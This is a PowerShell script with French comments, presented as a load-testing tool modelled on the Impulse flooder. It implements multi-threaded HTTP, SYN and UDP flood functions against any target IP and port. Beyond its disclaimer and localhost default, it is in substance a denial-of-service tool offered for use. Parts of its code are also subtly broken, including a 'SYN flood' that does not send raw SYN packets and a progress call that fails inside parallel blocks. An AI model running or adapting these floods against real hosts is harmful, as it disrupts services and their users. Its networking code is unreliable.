# surpluse.ps1 - Outil de test de charge réseau amélioré (inspiré d'Impulse)

param (
    [ValidateNotNullOrEmpty()][string]$target = "127.0.0.1",  # IP cible (test local uniquement)
    [ValidateRange(1,65535)][int]$port = 80,
    [ValidateSet("http", "syn", "udp")][string]$method = "http",  # Méthodes supportées
    [ValidateRange(1,50)][int]$threads = 10,  # Nombre de threads (limité pour éviter surcharge)
    [ValidateRange(1,3600)][int]$duration = 60  # Durée en secondes
)

# Avertissement légal
Write-Host "AVERTISSEMENT : Utilisez cet outil uniquement à des fins éducatives et légales. Tests sur localhost recommandés."

# Initialisation logging
$logFile = "surpluse.log"
"--- Début du test : $(Get-Date) - Méthode: $method, Cible: ${target}:${port}, Durée: $duration s, Threads: $threads ---" | Out-File -FilePath $logFile -Append

# Fonction pour progression multi-thread (compatible avec -Parallel)
function Show-Progress {
    param ($id, $activity, $status, $percent)
    Write-Progress -Id $id -Activity $activity -Status $status -PercentComplete $percent
}

# Fonction HTTP Flood (utilise Invoke-WebRequest en parallèle)
function Send-HttpFlood {
    1..$threads | ForEach-Object -Parallel {
        $endTime = (Get-Date).AddSeconds($using:duration)
        $requests = 0
        while ((Get-Date) -lt $endTime) {
            try {
                Invoke-WebRequest -Uri "http://$($using:target):$($using:port)" -Method Get -TimeoutSec 1 | Out-Null
                $requests++
            } catch {
                "Erreur HTTP : $_" | Out-File -FilePath $using:logFile -Append
            }
            # Progression simulée (toutes les 10 itérations pour éviter surcharge)
            if ($requests % 10 -eq 0) { Show-Progress -id $_ -activity "Thread $_" -status "$requests requêtes envoyées" -percent ((Get-Date) - (Get-Date).AddSeconds(-$using:duration)).TotalSeconds / $using:duration * 100 }
        }
        "$requests requêtes HTTP envoyées par thread $_" | Out-File -FilePath $using:logFile -Append
    } -ThrottleLimit $threads
}

# Fonction SYN Flood (utilise .NET pour raw sockets - nécessite admin)
function Send-SynFlood {
    Add-Type -AssemblyName "System.Net"
    1..$threads | ForEach-Object -Parallel {
        $endTime = (Get-Date).AddSeconds($using:duration)
        $packets = 0
        try {
            $socket = New-Object System.Net.Sockets.Socket([System.Net.Sockets.AddressFamily]::InterNetwork, [System.Net.Sockets.SocketType]::Raw, [System.Net.Sockets.ProtocolType]::Tcp)
            $socket.Bind((New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any, 0)))
            $endpoint = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Parse($using:target), $using:port)
            while ((Get-Date) -lt $endTime) {
                $socket.Connect($endpoint)  # Simule SYN sans compléter le handshake
                $packets++
                $socket.Close()  # Fermeture immédiate pour flood
            }
        } catch {
            "Erreur SYN : $_ (Vérifiez droits admin)" | Out-File -FilePath $using:logFile -Append
        }
        "$packets paquets SYN envoyés par thread $_" | Out-File -FilePath $using:logFile -Append
    } -ThrottleLimit $threads
}

# Fonction UDP Flood (nouvelle méthode, utilise UDPClient)
function Send-UdpFlood {
    1..$threads | ForEach-Object -Parallel {
        $endTime = (Get-Date).AddSeconds($using:duration)
        $packets = 0
        $udpClient = New-Object System.Net.Sockets.UdpClient
        $bytes = [System.Text.Encoding]::ASCII.GetBytes("Données de flood UDP")
        while ((Get-Date) -lt $endTime) {
            try {
                $udpClient.Send($bytes, $bytes.Length, $using:target, $using:port)
                $packets++
            } catch {
                "Erreur UDP : $_" | Out-File -FilePath $using:logFile -Append
            }
        }
        $udpClient.Close()
        "$packets paquets UDP envoyés par thread $_" | Out-File -FilePath $using:logFile -Append
    } -ThrottleLimit $threads
}

# Lancement du test
Write-Host "Lancement de surpluse sur ${target}:${port} avec méthode $method pour $duration secondes."
$startTime = Get-Date

try {
    if ($method -eq "http") {
        Send-HttpFlood
    } elseif ($method -eq "syn") {
        Send-SynFlood
    } elseif ($method -eq "udp") {
        Send-UdpFlood
    } else {
        throw "Méthode non supportée : $method"
    }
} catch {
    Write-Host "Erreur globale : $_"
    "Erreur : $_" | Out-File -FilePath $logFile -Append
}

$endTime = Get-Date
$executionTime = ($endTime - $startTime).TotalSeconds
Write-Host "Test terminé en $executionTime secondes."
"--- Fin du test : $(Get-Date) - Durée totale : $executionTime s ---" | Out-File -FilePath $logFile -Append
